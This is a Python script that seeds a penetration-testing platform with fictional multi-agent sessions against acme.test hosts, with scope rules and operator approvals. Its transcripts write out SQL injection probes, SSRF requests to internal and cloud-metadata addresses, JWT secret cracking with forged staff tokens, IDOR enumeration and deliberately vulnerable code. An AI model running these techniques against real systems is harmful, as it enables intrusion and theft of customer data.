            "52  def search(q: str, sort: str = 'name'):\n53      sql = (\n54          \"SELECT id, name, price FROM products \"\n"
            "55          f\"WHERE name ILIKE '%{q}%' \"\n56          f\"ORDER BY {sort}\"\n57      )\n58      return db.execute(sql)")
    ca.say("`search()` formats `q` and `sort` straight into SQL — flagged for the planner. Recording the overview, "
           "the component map and the file index.")
    ca.raw({"kind": "data_marker", "rows": ["overview", "file-index"]})

    asp = S("asp", "planner: storefront + API", "attack-surface-planner", parent="ca", model=M_OPUS, start=14, end=24,
            usage=(940_000, 23_800, 610_000, 90_000), ctx=(76_000, 200_000), handover="System overview + file index",
            summary="7 surfaces, 8 endpoints, test plan written.")
    asp.say("Building the attack surface from the overview and file index, one researcher per surface.")
    asp.call("http_request", {"method": "GET", "url": "https://api.acme.test/openapi.json"},
             "HTTP/1.1 200 OK\ncontent-type: application/json\n\n{\"openapi\": \"3.1.0\", \"paths\": {\"/api/products/search\": {...}, "
             "\"/api/orders/{id}\": {...}, \"/v1/media/proxy\": {...}, \"/auth/login\": {...}}}")
    asp.say("Spawning researchers: search, orders/IDOR, reviews, media proxy, auth, admin, rate limits.")

    researchers = [
        ("vr-search", "researcher: product search", 24, 40, "done", (1_310_000, 31_200, 980_000, 80_000)),
        ("vr-acct", "researcher: account & orders (IDOR)", 25, 112, "idle", (1_120_000, 27_600, 820_000, 70_000)),
        ("vr-reviews", "researcher: product reviews", 26, 48, "done", (760_000, 19_400, 540_000, 60_000)),
        ("vr-img", "researcher: image proxy", 27, 103, "done", (990_000, 24_100, 700_000, 60_000)),
        ("vr-auth", "researcher: auth & sessions", 28, 80, "done", (1_050_000, 26_300, 760_000, 70_000)),
        ("vr-jwt", "researcher: JWT tokens", 29, 74, "done", (680_000, 16_900, 480_000, 50_000)),
        ("vr-rl", "researcher: login & OTP rate limits", 30, 63, "stopped", (420_000, 9_800, 250_000, 30_000)),
        ("vr-admin", "researcher: admin portal", 60, 158, "running", (870_000, 21_500, 610_000, 60_000)),
        ("vr-upload", "researcher: avatar upload", 118, 158, "running", (310_000, 7_900, 180_000, 30_000)),
    ]
    R = {}
    for key, name, a, b, final, u in researchers:
        R[key] = S(key, name, "vulnerability-researcher", parent="asp", start=a, end=b, final=final, usage=u,
                   ctx=(int(u[0] / 14), 200_000), handover=name.split(": ", 1)[1],
                   end_reason="rate_limit" if final == "stopped" else None,
                   end_detail="provider returned HTTP 429 five times; retry budget exhausted" if final == "stopped" else None)
    rs = R["vr-search"]
    rs.say("Probing `q` on /api/products/search for injection.")
    rs.shell("curl -s 'https://api.acme.test/api/products/search?q=shoe%27' | head -c 200",
             "{\"detail\":\"syntax error at or near \\\"%\\\"\\nLINE 1: ...products WHERE name ILIKE '%shoe'%' ORDER BY name\"}")
    rs.shell("for q in \"shoe' AND 1=1-- -\" \"shoe' AND 1=2-- -\"; do curl -s -G --data-urlencode \"q=$q\" "
             "https://api.acme.test/api/products/search | jq '.items|length'; done", "24\n0")
    rs.say("Boolean conditions change the result count — reporting a critical SQL injection.")
    ra = R["vr-acct"]
    ra.say("Comparing order access between qa-buyer-a and qa-buyer-b.")
    ra.call("http_request", {"method": "GET", "url": "https://api.acme.test/api/orders/10482",
                             "headers": {"Authorization": "Bearer <qa-buyer-b token>"}},
            "HTTP/1.1 200 OK\ncontent-type: application/json\n\n{\"id\": 10482, \"customer\": \"qa-buyer-a\", \"total\": 89.90, "
            "\"ship_to\": \"[redacted]\"}")
    ra.shell("ffuf -u 'https://api.acme.test/api/orders/FUZZ/invoice.pdf' -w ids.txt -H 'Authorization: Bearer $TOKEN_B' "
             "-mc 200 -s | head -5", "10477\n10479\n10482\n10483\n10486")
    ra.say("Invoices share the missing ownership check. Waiting for the orchestrator to approve a wordlist helper "
           "before a wider retest.")
    rv = R["vr-reviews"]
    rv.say("Reviews accept raw HTML; checking where it renders.")
    rv.call("read_file", {"path": "src/templates/review.html"}, "12  <div class=\"review\">\n13    <h4>{{ r.title }}</h4>\n"
            "14    {{ r.html | safe }}\n15  </div>")
    ri = R["vr-img"]
    ri.say("Testing the media proxy with an external and an internal URL.")
    ri.shell("curl -s -o /dev/null -w '%{http_code} %{size_download}\\n' "
             "'https://api.acme.test/v1/media/proxy?url=http://example.com/logo.png&w=64'", "200 1843")
    ri.shell("curl -s 'https://api.acme.test/v1/media/proxy?url=http://10.0.0.5:8500/v1/status/leader'", "\"10.0.0.5:8300\"")
    ri.say("The proxy reaches the staging VLAN. Reporting SSRF and recording the internal Consul agent as loot.")
    rau = R["vr-auth"]
    rau.say("Checking the post-login redirect and password reset flow.")
    rau.shell("curl -s -o /dev/null -w '%{http_code} %{redirect_url}\\n' 'https://shop.acme.test/auth/callback?next=//example.com'",
              "302 https://shop.acme.test/")
    rj = R["vr-jwt"]
    rj.say("Captured a customer token; HS256. Handing the crack to a helper.")
    rl = R["vr-rl"]
    rl.say("Measuring rate limits on /auth/login and /auth/otp/verify.")
    rl.shell("seq 1 25 | xargs -I{} curl -s -o /dev/null -w '%{http_code}\\n' -X POST https://api.acme.test/auth/login "
             "-d 'email=qa-buyer-a@acme.test&password=wrong' | sort | uniq -c", "     20 401\n      5 429")
    rl.raw({"kind": "error", "message": "Provider rate limit (HTTP 429) — retried 5 times, giving up."})
    rad = R["vr-admin"]
    rad.say("Enumerating admin routes with a forged staff token (from the JWT finding).")
    rad.call("http_request", {"method": "POST", "url": "https://admin.acme.test/admin/export",
                              "body": "format=csv&scope=customers"},
             "HTTP/1.1 200 OK\ncontent-type: text/csv\ncontent-disposition: attachment; filename=customers.csv\n\n"
             "id,email,created\n1,[redacted],2025-11-02\n…")
    rad.say("Export accepts a cross-site form post. Proposed a validator; started a helper to enumerate routes.")
    ru = R["vr-upload"]
    ru.say("Checking avatar upload content-type handling.")
    ru.shell("curl -s -F 'file=@probe.svg;type=image/svg+xml' -H \"Authorization: Bearer $TOKEN_A\" "
             "https://api.acme.test/api/account/avatar", "{\"url\": \"https://cdn.acme.test/avatars/5521.svg\"}")

    S("sk-sqli", "skeptic: SQLi in product search", "skeptic", parent="vr-search", start=40, end=45,
      usage=(240_000, 6_100, 160_000, 20_000), ctx=(31_000, 200_000)).say(
        "No sanitiser on the path from `q` to `db.execute`; the finding survives.")
    S("sk-redirect", "skeptic: open redirect", "skeptic", parent="vr-auth", start=71, end=75,
      usage=(190_000, 4_800, 120_000, 15_000), ctx=(26_000, 200_000)).say(
        "An allowlist check at src/auth/callback.py:22 runs before the redirect. Doubtful.")

    V = {}
    for key, name, parent, a, b, final, u in [
        ("val-sqli", "validator: SQL injection in search", "sk-sqli", 45, 54, "done", (620_000, 15_200, 430_000, 40_000)),
        ("val-idor", "validator: IDOR on order details", "vr-acct", 50, 59, "done", (480_000, 11_600, 330_000, 30_000)),
        ("val-xss", "validator: stored XSS in reviews", "vr-reviews", 49, 67, "done", (540_000, 13_900, 360_000, 40_000)),
        ("val-redirect", "validator: open redirect", "sk-redirect", 75, 79, "done", (210_000, 5_200, 140_000, 15_000)),
        ("val-jwt", "validator: weak JWT secret", "vr-jwt", 74, 91, "done", (560_000, 14_100, 380_000, 40_000)),
        ("val-chain", "validator: forged staff token -> export", "val-jwt", 91, 101, "paused", (330_000, 8_400, 210_000, 20_000)),
        ("val-ssrf", "validator: SSRF via image proxy", "vr-img", 103, 158, "waiting_user", (450_000, 11_200, 300_000, 30_000)),
    ]:
        V[key] = S(key, name, "validator", parent=parent, start=a, end=b, final=final, usage=u,
                   ctx=(int(u[0] / 9), 200_000), handover=name.split(": ", 1)[1])
    V["val-sqli"].say("Building a minimal boolean-based PoC; no data is read beyond `version()`.").shell(
        "python outputs/validation/poc_sqli_search.py --target https://api.acme.test",
        "[+] true condition: 24 rows\n[+] false condition: 0 rows\n[+] version(): PostgreSQL 15.6\nVALIDATED")
    V["val-idor"].say("Reproducing with the two QA accounts only.").shell(
        "python outputs/validation/poc_idor_orders.py --as qa-buyer-b --order 10482", "[+] 200 — order of qa-buyer-a returned\nVALIDATED")
    V["val-xss"].say("Posting a callback-only payload and opening the review queue as staff.")
    V["val-redirect"].say("Trying 13 bypass variants of `next`.").shell(
        "python outputs/validation/redirect_variants.py", "13 variants tested, 0 redirected off-site\nREFUTED")
    V["val-jwt"].say("A helper is cracking the HS256 secret.")
    V["val-chain"].say("Chaining the forged staff token into the customer export. Paused by the operator before any export.")
    vs = V["val-ssrf"]
    vs.say("Validating the SSRF candidate from researcher: image proxy. Plan: confirm internal reachability, then "
           "capture one read-only proof without touching data.")
    vs.call("read_file", {"path": "src/media/proxy.py", "offset": 24, "limit": 12},
            "24  async def proxy(url: str, w: int = 0, h: int = 0):\n25      # TODO: allowlist hosts\n"
            "31      r = await client.get(url, follow_redirects=True, timeout=5)\n32      return resize(r.content, w, h)")
    vs.call("http_request", {"method": "GET", "url": "https://api.acme.test/v1/media/proxy?url=http://example.com/"},
            "HTTP/1.1 200 OK\ncontent-type: text/html; charset=UTF-8\nx-proxy-cache: MISS\n\n<!doctype html><title>Example Domain</title>…")
    vs.shell("curl -s -o /dev/null -w '%{http_code} %{time_total}\\n' "
             "'https://api.acme.test/v1/media/proxy?url=http://10.0.0.5:8500/v1/status/leader'", "200 0.084")
    vs.shell("curl -s --max-time 5 'https://api.acme.test/v1/media/proxy?url=http://169.254.169.254/latest/meta-data/'",
             "curl: (28) Operation timed out after 5001 milliseconds with 0 bytes received", exit_code=28)
    vs.raw({"kind": "question_auto_answered",
            "question": "Is the staging VLAN 10.0.0.0/28 in scope for pivots through the proxy, or only for direct testing?",
            "answer": "In scope for read-only GET requests (standing instructions). Do not send state-changing "
                      "requests to internal services.", "source": "standing", "category": "scope"})
    vs.say("The metadata endpoint is filtered, but the internal Consul agent answers. Reading the service catalog "
           "would show the impact; it is a request to an internal host, so I am asking first.")
    vs.raw({"kind": "permission_request_marker"})

    H = [
        ("helper-wordlist", "helper: invoice id wordlist", "val-invoice", 100, 104, "done", (82_000, 3_100, 40_000, 8_000)),
        ("helper-hashcat", "helper: crack HS256 secret", "val-jwt", 76, 83, "done", (120_000, 4_400, 60_000, 10_000)),
        ("helper-ffuf", "helper: enumerate admin routes", "vr-admin", 130, 158, "running", (96_000, 3_600, 50_000, 8_000)),
    ]
    for key, name, parent, a, b, final, u in H:
        h = S(key, name, "helper", parent=parent, model=M_HAIKU, start=a, end=b, final=final, usage=u,
              ctx=(int(u[0] / 4), 200_000), handover=name.split(": ", 1)[1])
        if key == "helper-hashcat":
            h.shell("hashcat -m 16500 -a 0 token.jwt wordlists/top14m.txt --quiet",
                    "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiI1NTIxIn0.kq…:acme-demo-jwt-secret-NOT-REAL")
        elif key == "helper-ffuf":
            h.shell("ffuf -u https://admin.acme.test/admin/FUZZ -w wordlists/admin-routes.txt -mc 200,302,403 -s",
                    "export\norders\nreviews\nusers\ncanary\nsettings")
        else:
            h.shell("seq 10400 10600 > ids.txt && wc -l ids.txt", "201 ids.txt")

    # ---- more of the run, so the agent map is dense (researchers, skeptics, validators, helpers) ----
    def more(key, name, role, parent, a, b, final, u, model=M_SONNET, say=None, shell=None):
        s = S(key, name, role, parent=parent, model=model, start=a, end=b, final=final, usage=u,
              ctx=(int(u[0] / 8), 200_000), handover=name.split(": ", 1)[-1])
        if say:
            s.say(say)
        if shell:
            s.shell(*shell)
        return s

    more("vr-graphql", "researcher: GraphQL API", "vulnerability-researcher", "asp", 121, 158, "running",
         (290_000, 7_400, 170_000, 20_000), say="Introspection is enabled; mapping queries that skip REST checks.",
         shell=("curl -s -X POST https://api.acme.test/graphql -H 'Content-Type: application/json' "
                "-d '{\"query\":\"{__schema{queryType{name}}}\"}'", "{\"data\":{\"__schema\":{\"queryType\":{\"name\":\"Query\"}}}}"))
    more("vr-reset", "researcher: password reset flow", "vulnerability-researcher", "asp", 31, 79, "done",
         (520_000, 12_900, 360_000, 40_000), say="Reset tokens survive a successful reset; recording the finding.")
    more("vr-cart", "researcher: cart & pricing", "vulnerability-researcher", "asp", 33, 70, "done",
         (470_000, 11_300, 330_000, 30_000), say="Prices are recomputed server-side; checking quantity edge cases.")
    more("vr-cors", "researcher: CORS & headers", "vulnerability-researcher", "asp", 35, 150, "idle",
         (260_000, 6_200, 150_000, 20_000), say="CORS reflects only *.acme.test origins. Waiting for the helper.")
    more("sk-cart", "skeptic: negative quantity", "skeptic", "vr-cart", 58, 62, "done", (150_000, 3_900, 90_000, 10_000),
         say="Quantity is clamped in src/api/cart.py:44; doubtful.")
    more("val-cart", "validator: negative quantity", "validator", "sk-cart", 62, 69, "done", (230_000, 5_600, 150_000, 15_000),
         say="Order total never drops below the item price. Refuted.")
    more("sk-invoice", "skeptic: IDOR on invoices", "skeptic", "vr-acct", 94, 98, "done", (160_000, 4_200, 100_000, 10_000),
         say="Same missing ownership check as get_order; survives.")
    more("val-invoice", "validator: IDOR on invoices", "validator", "sk-invoice", 99, 158, "running",
         (280_000, 7_000, 180_000, 20_000), say="Downloading one invoice of qa-buyer-a as qa-buyer-b.")
    more("val-reset", "validator: reset token reuse", "validator", "vr-reset", 80, 158, "running",
         (310_000, 7_700, 200_000, 20_000), say="Replaying a used reset link against qa-buyer-b.")
    more("val-ato", "validator: reset -> account takeover", "validator", "val-reset", 140, 158, "running",
         (120_000, 3_100, 70_000, 10_000), say="Chaining the replayed reset into a session for qa-buyer-b only.")
    more("val-xss-admin", "validator: XSS -> staff session", "validator", "val-xss", 68, 76, "paused",
         (210_000, 5_300, 130_000, 15_000), say="Paused by the operator before touching a real staff session.")
    more("helper-gql", "helper: GraphQL schema dump", "helper", "vr-graphql", 125, 158, "running",
         (70_000, 2_600, 30_000, 6_000), model=M_HAIKU,
         shell=("python tools/gql_dump.py https://api.acme.test/graphql > schema.json && jq '.types|length' schema.json", "212"))
    more("helper-cors", "helper: CORS origin fuzz", "helper", "vr-cors", 140, 147, "done",
         (60_000, 2_100, 25_000, 5_000), model=M_HAIKU,
         shell=("python tools/cors_fuzz.py https://api.acme.test --origins origins.txt", "0 of 48 hostile origins reflected"))
    more("helper-kid", "helper: JWT kid header fuzz", "helper", "val-chain", 93, 97, "done",
         (55_000, 1_900, 22_000, 5_000), model=M_HAIKU,
         shell=("python tools/jwt_kid_fuzz.py token.jwt", "kid header ignored by the verifier"))
    more("helper-params", "helper: search parameter discovery", "helper", "vr-search", 28, 33, "done",
         (65_000, 2_300, 28_000, 5_000), model=M_HAIKU,
         shell=("ffuf -u 'https://api.acme.test/api/products/search?FUZZ=1' -w params.txt -mc 200 -fs 512 -s", "q\nsort\npage\nsize"))

    rep = S("reporter", "reporter", "reporter", parent="val-sqli", start=148, end=158, final="idle",
            usage=(380_000, 18_600, 240_000, 30_000), ctx=(52_000, 200_000), handover="validated findings + evidence")
    rep.say("Drafted the executive summary, findings overview and methodology. Waiting for the SSRF validation "
            "before the final pass.")

    setup = S("setup", "setup", "setup", kind="setup", model=M_SONNET, start=150, end=158, final="idle",
              usage=(96_000, 4_100, 40_000, 8_000), ctx=(22_000, 200_000), pid=DRAFT_PID)
    setup.user("Black-box test of the partner API at partners.acme.test, bug-bounty style. Read-only on production data.")
    setup.call("get_setup", {}, "{\"mode\": \"bugbounty\", \"targets\": [], \"seats\": {}, \"preflight\": {\"errors\": 3}}")
    setup.say("Set it up as a bug-bounty engagement: target `https://partners.acme.test`, read-only rules of "
              "engagement, and the default bug-bounty pipeline on the gateway connection.")
    setup.call("update_setup", {"patch": {"mode": "bugbounty", "targets": ["https://partners.acme.test"],
                                          "scope": "In scope: partners.acme.test (read-only)."},
                                "reason": "operator described the target"},
               "{\"ok\": true, \"seats\": {\"recon-explorer\": \"gateway / claude-sonnet-4-5\", "
               "\"reporter\": \"gateway / claude-sonnet-4-5\"}, \"preflight\": {\"errors\": 0, \"warnings\": 2}}")
    setup.raw({"kind": "setup_update", "patch": {"mode": "bugbounty"}, "reason": "operator described the target"})
    setup.say("Preflight is clean apart from two warnings. Do you want a token budget? 20M tokens and 3 hours "
              "of active time is typical for one API.")
    setup.user("20M tokens, 3 hours. Keep it supervised.")
    setup.call("update_setup", {"patch": {"token_budget": 20000000, "time_budget_min": 180, "autonomy": "supervised"},
                                "reason": "operator set budgets"},
               "{\"ok\": true, \"preflight\": {\"errors\": 0, \"warnings\": 1}}")
    setup.raw({"kind": "setup_update", "patch": {"token_budget": 20000000}, "reason": "operator set budgets"})
    setup.say("Done. Before I can start, please confirm you are authorized to test partners.acme.test within this scope.")


# ----------------------------------------------------------------------------------------------------------
# Main
# ----------------------------------------------------------------------------------------------------------
def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    ap.add_argument("--data-dir", required=True)
    ap.add_argument("--backend", required=True, help="the backend/ dir whose app package must be used")
    args = ap.parse_args(argv)
    data_dir = Path(args.data_dir).resolve()
    if Path(os.environ.get("SONATA_DATA_DIR", "")).resolve() != data_dir or \
            Path(os.environ.get("PENTEST_DB", "")).resolve() != data_dir / "app.db":
        print("refusing to seed: SONATA_DATA_DIR / PENTEST_DB must point at --data-dir", file=sys.stderr)
        return 2
    if Path.cwd().resolve() != data_dir:
        os.chdir(data_dir)
    sys.path.insert(0, str(Path(args.backend).resolve()))
    import app  # noqa: PLC0415
    if Path(args.backend).resolve() not in Path(app.__file__).resolve().parents:
        print(f"refusing to seed: app imported from {app.__file__}", file=sys.stderr)
        return 2
    return asyncio.run(_seed(data_dir))


async def _seed(data_dir: Path) -> int:  # noqa: C901 — a linear script
    from app import autonomy, budget, knowledge as kmod, loot, mcp, orchestrator, schemas, state, transcripts
    from app.db import db
    from app.knowledge import knowledge

    # deterministic clocks / ids inside the backend modules this process uses
    for mod in (kmod, loot):
        if hasattr(mod, "_now"):
            mod._now = CLOCK.iso
    for mod in (orchestrator, autonomy, budget):
        mod.time = _TimeProxy()
    orchestrator.uuid = _UuidProxy()

    # fake source tree for the white-box part (the working dir is relative to the data dir)
    src = data_dir / WORKDIR / "src"
    for rel, body in {
        "api/products.py": "def search(q, sort='name'):\n    sql = f\"SELECT id, name, price FROM products WHERE name ILIKE '%{q}%'\"\n",
        "api/orders.py": "def get_order(order_id):\n    return Order.get(order_id)  # no ownership check\n",
        "auth/jwt.py": "SECRET = os.environ.get('JWT_SECRET', 'changeme')\n",
        "media/proxy.py": "async def proxy(url):\n    return await client.get(url, follow_redirects=True)\n",
        "README.md": "# Acme Storefront (fictional demo source)\n",
    }.items():
        p = src / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(body, encoding="utf-8")

    # ---- connections, MCP servers, settings ----
    db.put("providers", GATEWAY, {"id": GATEWAY, **schemas.ProviderBody(
        name="LiteLLM gateway", kind="openai-compatible", base_url="http://127.0.0.1:4000/v1",
        api_key="env:ACME_DEMO_GATEWAY_KEY",
        models=f"{M_OPUS},{M_SONNET},{M_HAIKU}", context_window=200000, reasoning_effort="medium").model_dump()})
    db.put("providers", OLLAMA, {"id": OLLAMA, **schemas.ProviderBody(
        name="Local Ollama", kind="ollama", base_url="http://127.0.0.1:11434/v1",
        models="qwen2.5-coder:32b,llama3.1:70b").model_dump()})
    mcp.create({"id": "5d2c8e1f4a70", "name": "burp", "transport": "http", "url": "http://127.0.0.1:9876/mcp",
                "enabled": True, "default_on": False, "note": "Burp Suite MCP bridge (proxy history, repeater)"})
    mcp.create({"id": "a07b3c9d1e46", "name": "ida-pro", "transport": "stdio", "command": "ida-mcp",
                "args": ["--headless"], "enabled": False, "default_on": False, "note": "Binary analysis (off)"})
    db.put("settings", "singleton", {**state.SETTINGS, "agent_shells": ["bash", "powershell"],
                                     "tiers": {"heavy": {"provider_id": GATEWAY, "model": M_OPUS},
                                               "standard": {"provider_id": GATEWAY, "model": M_SONNET}}})

    def seat(i, role, model):
        return {"id": f"seat{i:02d}", "name": role, "role": role, "runtime": "openai", "provider_id": GATEWAY,
                "model": model}

    pentest = {"id": PID, **schemas.PentestBody(
        name="Acme Storefront — external assessment", product="Acme Storefront (web shop, REST API, staff portal)",
        objective="Find exploitable issues in the storefront, API and staff portal and show the impact on customer data.",
        target_type="web", target_address="https://shop.acme.test",
        targets=["https://shop.acme.test", "https://api.acme.test", "https://admin.acme.test"],
        access_notes="Two customer test accounts (qa-buyer-a, qa-buyer-b) issued by the client.",
        working_dir=WORKDIR, mode="pentest",
        scope="In scope: shop.acme.test, api.acme.test, admin.acme.test; 10.0.0.0/28 (staging VLAN, read-only).\n"
              "Out of scope: payments.acme.test (third-party PSP), *.example.com, denial of service.",
        skeptic=True, token_budget=40_000_000, agent_token_budget=3_000_000, time_budget_min=240, max_concurrent=6,
        # supervised + watchdog off: the autonomy watchdog would otherwise auto-launch agents (e.g. the
        # orchestrator seat) as soon as the UI polls the engagement.
        autonomy="supervised", watchdog=False, gap_fill=False, standing_instructions="Read-only against 10.0.0.0/28. Never export real customer data; "
        "stop at the first row.", orchestrator_mode=True, orchestrator_decision_timeout_s=0,
        orchestrator_token_budget=4_000_000).model_dump(),
        "agents": [seat(1, "code-analysis", M_OPUS), seat(2, "attack-surface-planner", M_OPUS),
                   seat(3, "vulnerability-researcher", M_SONNET), seat(4, "skeptic", M_SONNET),
                   seat(5, "validator", M_SONNET), seat(6, "reporter", M_SONNET)],
        "authorization_confirmed_at": T0 - 600}
    draft = {"id": DRAFT_PID, **schemas.PentestBody(
        name="Acme Partner API — bug bounty", product="Partner API", target_type="api",
        target_address="https://partners.acme.test", targets=["https://partners.acme.test"], mode="bugbounty",
        scope="In scope: partners.acme.test (read-only).\nOut of scope: payments.acme.test, *.example.com.",
        token_budget=20_000_000, time_budget_min=180, autonomy="supervised", watchdog=False, gap_fill=False,
        status="draft").model_dump(),
        "agents": [seat(1, "recon-explorer", M_SONNET), seat(2, "attack-surface-planner", M_OPUS),
                   seat(3, "vulnerability-researcher", M_SONNET), seat(4, "validator", M_SONNET),
                   seat(5, "reporter", M_SONNET)]}
    for p in (pentest, draft):
        state.PENTESTS[p["id"]] = p
        db.put("pentests", p["id"], p)
    base = state._outputs_dir(pentest)

    build_sessions()
    by_key = {s.key: s for s in SESSIONS}

    # ---- loot (first, so the publish path redacts these values in tool output) ----
    loot_ids = {}
    for minute, key, kind, title, value, user, where, works, notes in LOOT:
        CLOCK.at(minute)
        row = loot.record(base, kind=kind, title=title, value=value, username=user, where_found=where,
                          works_on=works, notes=notes, source_session_id=by_key[key].id, source_role=by_key[key].role)
        loot_ids[title] = row["id"]
    CLOCK.at(86)
    loot.mark_used(base, loot_ids["JWT HS256 signing secret"], by_key["val-jwt"].id, "signed a staff token for /admin/api")
    CLOCK.at(97)
    loot.mark_used(base, loot_ids["JWT HS256 signing secret"], by_key["vr-admin"].id, "forged staff session for route discovery")
    CLOCK.at(64)
    loot.mark_used(base, loot_ids["Staging admin portal login"], by_key["val-xss"].id, "opened the review queue as staff")

    # ---- knowledge rows + findings (ordered by time) ----
    timeline = []  # (minute, session key, event body) for the transcript
    written = []
    for minute, key, kind, title, loc, tags, body in data_rows() + extra_data_rows():
        CLOCK.at(minute)
        entry = knowledge.write_data(base, kind=kind, title=title, body=body, location=loc, tags=tags,
                                     source_role=by_key[key].role, source_session_id=by_key[key].id)
        written.append((minute, key, title, entry["id"]))
    # Cross-references between rows (what the Graph view draws as edges). The store has no write call for
    # `refs`, so they are added to each row's frontmatter — the file on disk is the data (knowledge.py).
    title_id = {t: eid for _m, _k, t, eid in written}
    for title, targets in DATA_REFS.items():
        _set_refs(knowledge, kmod, base, title_id[title], [title_id[t] for t in targets if t in title_id])
    for minute, key, _title, eid in written:
        timeline.append((minute, key, {"kind": "data", "entry": knowledge.get_data(base, eid)}))
    pocs = {"poc_sqli_search.py": "import requests\n# boolean-based proof, reads version() only\n",
            "poc_idor_orders.py": "import requests\n# reads one order of qa-buyer-a as qa-buyer-b\n",
            "poc_review_xss.py": "import requests\n# posts a callback-only payload\n",
            "poc_jwt_forge.py": "import jwt\n# signs a staff token with the recovered secret\n",
            "poc_stacktrace.sh": "curl -s 'https://api.acme.test/api/products/search?q=%27'\n"}
    for name, body in pocs.items():
        (Path(base) / "validation" / name).write_text(body, encoding="utf-8")
    fids = {}
    for minute, key, f, steps in sorted(findings(), key=lambda x: x[0]):
        CLOCK.at(minute)
        row = knowledge.write_finding(base, {**f, "source_role": by_key[key].role, "source_session_id": by_key[key].id})
        fids[f["title"]] = row["id"]
        timeline.append((minute, key, {"kind": "finding", "finding": {**row, "session_id": row.get("source_session_id")}}))
        for vkey, vmin, patch in steps:
            CLOCK.at(vmin)
            if "status" in patch:
                patch = {**patch, "validated_by": by_key[vkey].id}
            row = knowledge.update_finding(base, row["id"], patch)
            if "skeptic_verdict" in patch:
                row = knowledge.update_finding(base, row["id"], {"validation_entry": {
                    "by": by_key[vkey].id, "verdict": f"skeptic: {patch['skeptic_verdict']}",
                    "at": CLOCK.iso(), "notes": patch.get("skeptic_reason", "")}})
            # the deciding agent re-publishes the updated finding (as validate_finding does live)
            timeline.append((vmin, vkey, {"kind": "finding", "finding": {**row, "session_id": row.get("source_session_id")}}))
    CLOCK.at(104)
    CLOCK.at(94)
    row = knowledge.update_finding(base, fids["IDOR on invoice PDF download"], {"duplicate_of": fids["IDOR on order details"]})
    timeline.append((94, "vr-acct", {"kind": "finding", "finding": {**row, "session_id": row.get("source_session_id")}}))
    CLOCK.at(104)
    row = knowledge.update_finding(base, fids["SSRF via image proxy"], {"held_by": by_key["val-ssrf"].id})
    timeline.append((104, "val-ssrf", {"kind": "finding", "finding": {**row, "session_id": row.get("source_session_id")}}))

    # ---- orchestrator: decisions, queue, pending proposals, state note ----
    def prop(minute, role, brief, by, reason, target=None):
        CLOCK.at(minute)
        return orchestrator.create_proposal(PID, role=role, brief=brief, target=target,
                                            requested_by=by_key[by].id if by else "", reason=reason)

    early = [
        (14, "attack-surface-planner", "Plan the attack surface from the overview and file index.", "ca", "stage finished", None,
         ("approve", "Recon complete; planner next.")),
        (24, "vulnerability-researcher", "Product search: injection in q / sort.", "asp", "surface planned", "https://api.acme.test",
         ("approve", "High-rank file src/api/products.py.")),
        (24, "vulnerability-researcher", "Orders + invoices: ownership checks.", "asp", "surface planned", "https://api.acme.test",
         ("approve", "Two QA accounts are available.")),
        (25, "vulnerability-researcher", "payments.acme.test checkout iframe.", "asp", "surface planned", "https://payments.acme.test",
         ("reject", "payments.acme.test is a third-party PSP and out of scope.")),
        (45, "validator", "Validate the SQL injection in product search.", "sk-sqli", "skeptic: survives", "https://api.acme.test",
         ("approve", "Critical; minimal boolean proof only.")),
        (50, "validator", "Validate IDOR on order details across all customers.", "vr-acct", "finding recorded", "https://api.acme.test",
         ("modify", "Narrowed to the two QA accounts; never read real customers.")),
        (74, "validator", "Validate the open redirect in /auth/callback.", "sk-redirect", "skeptic: doubtful", "https://shop.acme.test",
         ("approve", "Cheap to settle; skeptic doubts it.")),
        (91, "validator", "Chain the forged staff token into the customer export.", "val-jwt", "chain step", "https://admin.acme.test",
         ("approve", "Stop at the first exported row.")),
        (103, "validator", "Validate SSRF via the image proxy.", "vr-img", "finding recorded", "https://api.acme.test",
         ("approve", "Read-only GETs to 10.0.0.0/28.")),
        (112, "vulnerability-researcher", "Second researcher for product search (sort parameter).", "vr-search", "follow-up",
         "https://api.acme.test", ("handover", "Handed to the existing search validator instead of a new agent.")),
    ]
    for minute, role, brief, by, reason, target, (decision, why) in early:
        p = prop(minute, role, brief, by, reason, target)
        CLOCK.at(minute + 1.5)
        orchestrator.take_batch(PID)
        orchestrator.decide_proposal(PID, p["id"], decision, reason=why,
                                     handover_to=by_key["val-sqli"].id if decision == "handover" else None,
                                     brief="Validate IDOR using qa-buyer-a / qa-buyer-b only." if decision == "modify" else None)
    CLOCK.at(128)
    orchestrator.enqueue(PID, "agent_finished", {"digest": "researcher: image proxy finished — 1 finding (SSRF), 1 host fact."},
                         agent_id=by_key["vr-img"].id)
    CLOCK.at(131)
    orchestrator.enqueue(PID, "urgent_record", {"summary": "New credential in loot: staging admin portal login (still valid)."},
                         agent_id=by_key["ca"].id)
    pending = [
        (134, "validator", "Validate 'Admin export endpoint lacks CSRF protection' with a same-site PoC page; "
              "stop before any real export.", "vr-admin", "finding recorded", "https://admin.acme.test"),
        (139, "vulnerability-researcher", "GraphQL endpoint at api.acme.test/graphql has introspection enabled — "
              "map queries that skip the REST ownership checks.", "helper-ffuf", "new surface", "https://api.acme.test"),
        (142, "helper", "Generate invoice ids 10400-10600 for the IDOR retest (no requests).", "vr-acct",
              "helper requested", None),
    ]
    for minute, role, brief, by, reason, target in pending:
        prop(minute, role, brief, by, reason, target)
    CLOCK.at(145)
    orchestrator.set_state_note(PID, (
        "Phase: validation (3 of 5 stages done).\n"
        "Validated: SQLi in search, weak JWT secret (critical); IDOR on orders, stored XSS (high); stack traces (low).\n"
        "In progress: SSRF via image proxy, validator waiting on operator approval.\n"
        "Refuted: open redirect (host allowlist). Blocked: OTP rate limit needs an OTP-enabled test account.\n"
        "Rules: read-only on 10.0.0.0/28; payments.acme.test is out of scope. Next: CSRF validation, GraphQL deep-dive, final report."))

    # ---- autonomy counters + log ----
    for counter, n in (("auto_approved", 37), ("auto_answered", 4), ("escalated", 3), ("nudges", 2)):
        autonomy.bump(PID, counter, n)
    for minute, entry in [
        (56, {"session": by_key["val-idor"].id, "kind": "permission", "decision": "approved", "by": "policy",
              "reason": "in-scope GET", "summary": "http_request GET https://api.acme.test/api/orders/10482", "category": "in-scope"}),
        (107, {"session": by_key["val-ssrf"].id, "kind": "question", "decision": "answered", "by": "standing",
               "reason": "standing instructions", "summary": "Is 10.0.0.0/28 in scope for pivots?", "category": "scope"}),
        (152, {"session": by_key["val-ssrf"].id, "kind": "permission", "decision": "escalated", "by": "policy",
